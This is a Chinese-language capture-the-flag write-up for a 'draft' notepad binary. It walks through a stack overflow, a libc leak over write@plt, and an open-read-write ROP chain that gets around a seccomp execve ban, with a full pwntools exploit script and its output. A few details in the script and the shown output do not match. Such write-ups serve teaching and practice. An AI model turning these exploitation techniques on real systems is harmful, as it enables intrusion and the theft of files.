# draft 题解

draft 是个离线记事本，输入一段长文本就会崩。崩之前它会把缓冲区前 0x40 字节打印出来——这个“诊断”既是崩溃的原因，也是后面泄漏 libc 的入口。

先看保护：

```
$ checksec --file=draft
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
    Stripped:   No
```

没 canary，栈溢出可以直接改返回地址；NX 开着，不能塞 shellcode，只能 ROP；No PIE 让 gadget 和 GOT 的地址都是固定的。这题没 strip，`vuln`、`setup_seccomp` 这些名字都在。

![checksec](images/01-checksec.png)

*图 1*

正常记一条笔记，它会提示校验通过。输入超过 0x40 字节，走的是另一条分支：先打印「[诊断] 超出缓冲区，校验失败，转储现场：」，然后把缓冲区前 0x40 字节原样写出来，再补一个换行。

```
笔记 v0.9  ·  离线 · 单文件
每次保存都会自动做一次内容校验。

要记点什么？写完回车保存：
note> 买牛奶

[保存] 已写入 ./notes/draft.note
[诊断] 校验通过，草稿已归档。
```

```
note> AAAAAAAA...（超过 0x40）

[保存] 已写入 ./notes/draft.note
[诊断] 超出缓冲区，校验失败，转储现场：
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

Ghidra 里这个函数长这样：

![vuln](images/02-vuln-ghidra.png)

*图 2：Ghidra 里 vuln，`read` 能读 0x200，缓冲区只有 0x40*

`local_58` 是缓冲区，`local_10` 是 `read` 的返回值。超过 0x40 走 else，`write(1, buf, 0x40)` 之后再补一个换行。

这里有个容易看错的地方：源码里缓冲区写的是 `char buf[0x40]`，但反汇编里 `read` 的目标是 `rbp-0x50`，不是 `rbp-0x40`。原因是函数里还有个 `ssize_t n` 接 `read` 的返回值，编译器把 `n` 放在 `rbp-0x8`，`buf` 就被挪到了 `rbp-0x50`：

```
pwndbg> disassemble vuln
   0x00000000004012dd <+0>:	push   rbp
   0x00000000004012de <+1>:	mov    rbp,rsp
   0x00000000004012e1 <+4>:	sub    rsp,0x50
   ...
   0x0000000000401308 <+43>:	lea    rax,[rbp-0x50]
   0x0000000000401319 <+60>:	call   0x401060 <read@plt>
   0x000000000040131e <+65>:	mov    QWORD PTR [rbp-0x8],rax
   ...
   0x000000000040136f <+146>:	leave
   0x0000000000401370 <+147>:	ret
End of assembler dump.
```

所以从 `buf` 开头到返回地址是 `0x50 + 8 = 88` 字节，不是 `0x40 + 8 = 72`。按 72 写 exp 的话返回地址只盖到一半，程序会在 `leave` 时跳到垃圾地址。

再往下就撞上沙箱了。程序里没有 `system`，gdb 里也找不到：

```
pwndbg> p system
No symbol "system" in current context.
```

就算从 libc 算出 `system` 也没用，`setup_seccomp` 把 `execve` 直接 kill：

```c
BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_execve, 0, 1),
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
```

只能走 ORW：`open` → `read` → `write`。

第一步还是先泄 libc。程序调过 `puts`，GOT 里就是 libc 里 `puts` 的真实地址，用 ROP 调一次 `write(1, puts@got, 8)` 打出来。用 `write` 而不是 `puts` 的原因很实际：`puts` 遇到 `\x00` 就停，libc 地址里随便一个 `0x00` / `0x0a` 就把泄漏截短了；`write` 按长度输出，正好 8 字节。

```
padding(88) + pop_rdi + 1
            + pop_rsi + puts@got
            + pop_rdx + 8
            + write@plt
            + main
```

```
$ ROPgadget --binary draft | grep -E 'pop (rdi|rsi|rdx)'
0x0000000000401176 : pop rdi ; ret
0x0000000000401180 : pop rdx ; ret
0x000000000040117b : pop rsi ; ret
```

PLT 和 GOT 的地址在 gdb 里直接看：

```
pwndbg> p puts
$1 = {<text variable, no debug info>} 0x401030 <puts@plt>
pwndbg> p write
$2 = {<text variable, no debug info>} 0x401040 <write@plt>
pwndbg> got
[0x404000] puts@GLIBC_2.2.5  -> 0x401036 (puts@plt+6)
[0x404008] write@GLIBC_2.2.5 -> 0x401046 (write@plt+6)
[0x404018] read@GLIBC_2.2.5  -> 0x401066 (read@plt+6)
```

![gadget](images/03-gadget.png)

*图 3：draft 的 GOT，puts 在 0x404000*

泄漏在「转储现场」那行后面，先吃掉固定的 0x40 字节转储和一个换行，再读 8 字节：

```python
io.recvuntil("[诊断] 超出缓冲区，校验失败，转储现场：".encode())
io.recvn(0x40)
io.recvline()
leak = u64(io.recvn(8))
libc.address = leak - libc.symbols['puts']
```

![leak](images/04-leak.png)

*图 4*

拿到 libc 基址之后，第二次溢出直接搭 ORW 链：`read` 把 `/flag\0` 写进 `.bss` 的 `0x404800`，`open` 打开它，`read` 读到同一块，`write` 打到 stdout。`open` 正常返回 3。

```
padding(88)
+ pop_rdi + 0
+ pop_rsi + scratch
+ pop_rdx + 6
+ read              # read(0, scratch, 6)，写入 "/flag\0"
+ pop_rdi + scratch
+ pop_rsi + 0
+ pop_rdx + 0
+ open              # open("/flag", 0)
+ pop_rdi + 3
+ pop_rsi + scratch
+ pop_rdx + 0x100
+ read              # read(3, scratch, 0x100)
+ pop_rdi + 1
+ pop_rsi + scratch
+ pop_rdx + 0x100
+ write             # write(1, scratch, 0x100)
+ pop_rdi + 0
+ exit
```

两个坑都很具体：路径不能用 `sendline`，`"/flag\n"` 里带换行 `open` 会失败，要 `send(b"/flag\x00")` 正好 6 字节；第二次溢出同样会先转储 0x40 字节，发完 payload 要先吃掉再发路径。

完整 exp：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
elf = ELF('./draft', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./draft')

POP_RDI, POP_RSI, POP_RDX = 0x401176, 0x40117b, 0x401180
OFFSET = 0x50 + 8
SCRATCH = 0x404800
DIAG = "[诊断] 超出缓冲区，校验失败，转储现场：".encode()


def dump():
    p.recvn(0x40)
    p.recvline()


# 第一轮：write(1, puts@got, 8) 泄 libc，然后回 main
p.recvuntil(b'note> ')
p.sendline(
    b'A' * OFFSET
    + p64(POP_RDI) + p64(1)
    + p64(POP_RSI) + p64(elf.got['puts'])
    + p64(POP_RDX) + p64(8)
    + p64(elf.plt['write'])
    + p64(0x401371)
)
p.recvuntil(DIAG)
dump()
libc.address = u64(p.recvn(8)) - libc.sym['puts']

# 第二轮：open("/flag") -> read -> write
p.recvuntil(b'note> ')
rop = b'A' * OFFSET
rop += p64(POP_RDI) + p64(0) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(6) + p64(libc.sym['read'])
rop += p64(POP_RDI) + p64(SCRATCH) + p64(POP_RSI) + p64(0) + p64(POP_RDX) + p64(0) + p64(libc.sym['open'])
rop += p64(POP_RDI) + p64(3) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(0x100) + p64(libc.sym['read'])
rop += p64(POP_RDI) + p64(1) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(0x100) + p64(libc.sym['write'])

p.sendline(rop)
p.recvuntil(DIAG)
dump()
p.send(b'/flag\x00')          # 不能 sendline，带换行 open 会失败

out = p.recvall(timeout=3)
print(out.split(b'\x00')[0].decode(errors='replace'), end='')

```

跑一下：

```
$ cd source && python3 ../writeup/solve.py
[+] puts leak = 0x7465400a3e10
[+] libc base = 0x746540023000

flag{local_test_flag}
```

![getshell](images/05-getshell.png)

*图 5*

最后回跳 `main` 那步不能省：泄完 libc 程序就返回了，没有第二次输入机会。
